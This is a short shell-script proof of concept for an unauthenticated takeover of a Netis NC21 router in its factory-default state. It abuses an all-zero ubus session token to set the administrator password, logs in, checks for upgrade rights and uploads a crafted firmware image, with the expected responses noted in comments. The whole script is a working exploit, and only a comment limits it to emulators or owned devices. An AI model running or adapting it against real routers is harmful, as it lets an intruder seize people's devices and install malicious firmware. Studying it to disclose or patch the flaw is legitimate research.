#!/bin/sh
# Unauthenticated takeover of a Netis NC21 (factory-default state) and upload of a crafted firmware.
# ONLY run against an emulator / a device you own.  usage: sh takeover_and_upload.sh <host:port> <crafted.bin>
# The all-zero string is the "unauthenticated" ubus session token that the vendor login page itself uses (www/js/login.js).
DEV="$1"; IMG="$2"; ZERO=00000000000000000000000000000000; PW='PoC-Passw0rd-123'
ubus() { curl -s "http://$DEV/ubus" -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"call\",\"params\":[\"$1\",\"$2\",\"$3\",$4]}"; echo; }

echo "# 1. unauthenticated: set the administrator password"
ubus $ZERO routerd passwd_set "{\"user\":\"admin\",\"pwd\":\"$PW\"}"            # -> {"result":[0]}

echo "# 2. log in with it"
LOGIN=$(ubus $ZERO session login "{\"username\":\"admin\",\"password\":\"$PW\"}")  # -> {"result":[0,{"ubus_rpc_session":"..."}]}
echo "$LOGIN"
SID=$(echo "$LOGIN" | sed -n 's/.*"ubus_rpc_session":"\([0-9a-f]*\)".*/\1/p')

echo "# 3. the session now has the upgrade right"
ubus "$SID" session access '{"object":"system","function":"upgrade"}'            # -> {"result":[0,{"access":true}]}

echo "# 4. upload the crafted image (www/cgi-bin/upgrade runs 'sysupgrade -q -T', then 'sysupgrade -F -c')"
curl -s "http://$DEV/cgi-bin/upgrade?sid=$SID" -F "file1=@$IMG"; echo           # -> {"result":[0]} = accepted, flashing starts
